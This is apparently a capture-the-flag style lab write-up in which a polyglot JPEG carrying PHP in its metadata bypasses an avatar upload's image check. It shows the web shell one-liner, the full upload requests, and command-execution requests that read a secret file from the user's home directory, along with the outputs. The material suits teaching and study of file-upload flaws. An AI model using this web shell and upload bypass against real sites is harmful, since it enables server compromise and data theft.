![Get rce](images/06-remote-code-execution-via-polyglot-web-shell-upload/17-get-rce.png)
![Command secret](images/06-remote-code-execution-via-polyglot-web-shell-upload/18-command-secret.png)
![Command secret uniq](images/06-remote-code-execution-via-polyglot-web-shell-upload/19-command-secret-uniq.png)
![My account 3](images/06-remote-code-execution-via-polyglot-web-shell-upload/20-my-account-3.png)
![Secret retrieved via polyglot web shell upload](images/06-remote-code-execution-via-polyglot-web-shell-upload/21-lab-completed.png)

The lab validates that uploaded files are valid images. A plain PHP shell (`rce.php`) is rejected:

```
Error: file is not a valid image
Sorry, there was an error uploading your file.
```

Payload (`rce.php`):

```php
<?php echo system($_GET['command']); ?>
```

Creating a polyglot file: a valid JPEG image with embedded PHP code in its metadata/EXIF section. The file `rce.jpg` contains JPEG headers plus a PHP payload:

```http
POST /my-account/avatar HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary4ab31a37370b2458697beafeasad4o6
Content-Length: 366510
Origin: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary4ab31a37370b2458697beafeasad4o6
Content-Disposition: form-data; name="avatar"; filename="rce.jpg"
Content-Type: image/jpeg

[JPEG binary data with embedded PHP payload]
YOyaIFIF, , YAVExiFMM>F(, , yi, Photoshop 3.08BIMZ&Gyanhttp://ns.adobe.com/xap/1.0/<?xpacket
...
------geckoformboundary4ab31a37370b2458697beafeasad4o6--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 13:25:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 128

The file avatars/rce.jpg has been uploaded.
```

Uploading the PHP payload as a polyglot `rce.php` with `Content-Type: image/jpeg`:

```http
POST /my-account/avatar HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary4ab31a37370b245869f7beat646ad496
Content-Length: 366553
Origin: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundary4ab31a37370b245869f7beat646ad496
Content-Disposition: form-data; name="avatar"; filename="rce.php"
Content-Type: image/jpeg

YOvaIFIF, , YaVExifMMY>F(, , yi, Photoshop 3.08BIMZsGyanhttp://ns.adobe.com/xap/1.0/<?xpacket begin="in;"
id="WSMOMpCehiHzreSzNTczkcod" ?>
<x:xmpmeta xmlns:x='adobe:ns:meta/' x:xmptk="Image::ExifTool 11.88">
<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
<?php echo system($_GET['command']); ?>
<rdf:Description rdf:about=''
xmlns:tiff="http://ns.adobe.com/tiff/1.0/'>
<tiff:ResolutionUnit>2</tiff:ResolutionUnit>
<tiff:xResolution>300/1</tiff:xResolution>
<tiff:YResolution>300/1</tiff:YResolution>
</rdf:Description>
<rdf:Description rdf:about=''
xmlns:xmp='http://ns.adobe.com/xap/1.0/'>
<xmp:CreatorTool>Adobe Stock Platforms/xmp:CreatorTool>
</rdf:Description>
------geckoformboundary4ab31a37370b245869f7beat646ad496--
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 13:27:06 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 128

The file avatars/rce.php has been uploaded.
```

Accessing the polyglot shell with a command:

```http
GET /files/avatars/rce.php?command=id HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Priority: u=0, i
Te: trailers
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 13:30:57 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 366163

YOyaIFIF, , aVExifMmPoF(, , yi, Photoshop 3.08BIMZ.Gyanhttp://ns.adobe.com/xap/1.0/<?xpacket begin=" in
id="WSMOMpCehiHzreSzNTezkcod" ?>
<x:xmpmeta xmlns:x='adobe:ns:meta/' x:xmptk="Image::ExifTool 11.88">
<rdf:RDF xmlns:rdf=http://www.w3.org/1999/02/22-rdf-syntax-ns#>
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)
<rdf:Description rdf:about=''
```

Listing `/home/carlos/`:

```http
GET /files/avatars/rce.php?command=ls+/home/carlos/ HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Priority: u=0, i
Te: trailers
```

Response shows:

```
total 4
-rw-rw-r-- 1 carlos carlos 32 Dec 6 13:13 secret
-rw-rw-r-- 1 carlos carlos 32 Dec 6 13:13 secret
```

Reading the secret:

```http
GET /files/avatars/rce.php?command=cat+/home/carlos/secret HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Priority: u=0, i
Te: trailers
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 13:38:18 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 366114

kuahwkrmztrDXPQHJyPMDFWgmb3QG56G
```

Also with `uniq`:

```http
GET /files/avatars/rce.php?command=cat+/home/carlos/secret+|+uniq HTTP/2
Host: 0ae20020048ce951811f163e00fd0057.web-security-academy.net
Cookie: session=1TGSG7AnRnlLAjPtQSvPQRkhVpSQbBg
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ae20020048ce951811f163e00fd0057.web-security-academy.net/my-account
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Priority: u=0, i
Te: trailers
```

Response:

```
HTTP/2 200 OK
Date: Sun, 06 Dec 2026 13:39:04 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 366115

kuahwkrmztrDXPQHJyPMDFWgmb3QG56G
```

The secret `kuahwkrmztrDXPQHJyPMDFWgmb3QG56G` — polyglot JPEG+PHP passes image validation and executes PHP.



Root cause: Image validation insufficient; a polyglot file passes the image check but contains executable PHP code.
</details>

---

<details>
<summary>7. Web shell upload via race condition</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>
